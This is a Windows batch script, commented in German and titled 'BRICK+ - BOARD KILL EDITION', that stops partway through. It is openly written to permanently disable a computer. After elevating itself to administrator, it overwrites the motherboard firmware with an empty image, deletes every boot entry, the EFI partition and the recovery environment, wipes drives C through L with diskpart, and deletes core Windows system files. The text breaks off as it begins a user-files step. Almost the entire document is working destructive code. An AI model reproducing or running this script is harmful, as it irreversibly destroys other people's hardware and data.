@echo off
title BRICK+ - BOARD KILL EDITION
color 0C
setlocal enabledelayedexpansion

net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)

set "WINDIR=C:\Windows"
set "S32=%WINDIR%\System32"
set "SELF=%~f0"
set "SELFNAME=%~nx0"
set "HERE=%~dp0"
set "WORK=%TEMP%\brick.cmd"
set "LOG=%USERPROFILE%\_brick.log"

copy /y "%SELF%" "%WORK%" >nul 2>&1

echo ======================================
echo    BRICK+ - BOARD KILL EDITION
echo ======================================
echo   ADMIN OK ^| FW-Flash: %HERE%fptw64.exe
timeout /t 3 >nul
echo [%TIME%] START >> "%LOG%"

:: === 1: FIRMWARE / SPI-FLASH (MAINBOARD) ===
echo [%TIME%] STEP 1: SPI / FIRMWARE KILL
echo ---------------------------------------
:: Zuerst Original sichern (falls man doch reanimieren will)
if exist "%HERE%fptw64.exe" (
    echo   DUMPE ORIGINAL-FLASH...
    "%HERE%fptw64.exe" -d "%USERPROFILE%\_flashbackup.bin" >nul 2>&1

    :: Leeres Muell-Image bauen: 16 MB Nullen -> als "BIOS" flashen, volle Region
    fsutil file createnew "%TEMP%\brick.rom" 16777216 >nul 2>&1

    echo   FLASHE VOLLE REGION MIT MUELL...
    "%HERE%fptw64.exe" -f "%TEMP%\brick.rom" -me -bios -desc >nul 2>&1
    if errorlevel 1 (
        echo   Vollregion fehlgeschlagen - versuche nur BIOS-Region...
        "%HERE%fptw64.exe" -f "%TEMP%\brick.rom" -bios >nul 2>&1
    )
    if errorlevel 1 (
        echo   FPT-Flash fehlgeschlagen - Board bleibt unangetastet
    ) else (
        echo   FIRMWARE GEFLASHT - SPI KORRUPT
        echo [%TIME%] SPI GEFLASHT >> "%LOG%"
    )
) else (
    echo   fptw64.exe FEHLT - ueberspringe Firmware-Flash
)

:: BIOS-Settings / CMOS-Hinweise plattmachen (UEFI-Variablen via bcdedit)
bcdedit /set {fwbootmgr} displayorder {bootmgr} >nul 2>&1

:: === 2: BOOT / UEFI / RECOVERY VERNICHTEN ===
echo [%TIME%] STEP 2: BOOT KILL
bcdedit /delete {current} /f >nul 2>&1
bcdedit /delete {default} /f >nul 2>&1
bcdedit /delete {bootmgr} /f >nul 2>&1
for /f "tokens=1" %%a in ('bcdedit /enum ^| findstr /i "identifier"') do bcdedit /delete %%a /f >nul 2>&1

for %%F in ("C:\Boot\BCD" "C:\bootmgr" "C:\Boot\boot.sdi" "C:\Boot\memtest.exe") do (
    if exist "%%~F" ( attrib -r -s -h "%%~F" >nul 2>&1 & del /f /q "%%~F" >nul 2>&1 )
)

set "ESP="
for %%L in (R S T U V W X Y Z) do (
    if not defined ESP (
        mountvol %%L: /s >nul 2>&1
        if exist "%%L:\EFI" set "ESP=%%L:"
    )
)
if defined ESP (
    attrib -r -s -h "!ESP" /s /d >nul 2>&1
    del /f /q /s "!ESP" >nul 2>&1
    rd /s /q "!ESP" >nul 2>&1
    mountvol !ESP! /d >nul 2>&1
    echo   ESP GEPLATTET
)

if exist "C:\Recovery" (
    attrib -r -s -h "C:\Recovery" /s /d >nul 2>&1
    del /f /q /s "C:\Recovery" >nul 2>&1
    rd /s /q "C:\Recovery" >nul 2>&1
    echo   WINRE GELOESCHT
)
echo [%TIME%] BOOT TOT >> "%LOG%"
ping -n 2 127.0.0.1 >nul

:: === 3: DISK-HEADER (MBR/GPT) ZERSTOEREN ===
echo [%TIME%] STEP 3: DISK HEADER KILL
echo ---------------------------------------
for %%V in (C D E F G H I J K L) do (
    if exist "%%V:\" (
        echo   CLEAN ALL auf %%V: ...
        (echo select volume %%V & echo clean all) | diskpart >nul 2>&1
    )
)
echo [%TIME%] DISKS GECLEANED >> "%LOG%"
ping -n 2 127.0.0.1 >nul

:: === 4: SYSTEM32 / WINRE-RESTE ===
echo [%TIME%] STEP 4: CORE KILL
for %%f in (exe dll sys ocx cpl drv mui cat inf scr msc) do (
    for /r "%S32%" %%x in (*.%%f) do (
        if /i not "%%~nx"=="%SELFNAME%" if /i not "%%~nx"=="brick.cmd" del /f /q "%%x" >nul 2>&1
    )
)
for %%D in (
    "%S32%\config" "%S32%\drivers" "%S32%\DriverStore"
    "%WINDIR%\SysWOW64" "%WINDIR%\WinSxS" "%WINDIR%\Assembly"
    "%WINDIR%\Fonts" "%WINDIR%\INF" "%WINDIR%\Prefetch"
    "%WINDIR%\Microsoft.NET" "%WINDIR%\servicing"
) do (
    if exist "%%~D" ( del /f /q /s "%%~D\*" >nul 2>&1 & rd /s /q "%%~D" >nul 2>&1 )
)

:: === 5: USER FILES ===
for %%f in (ex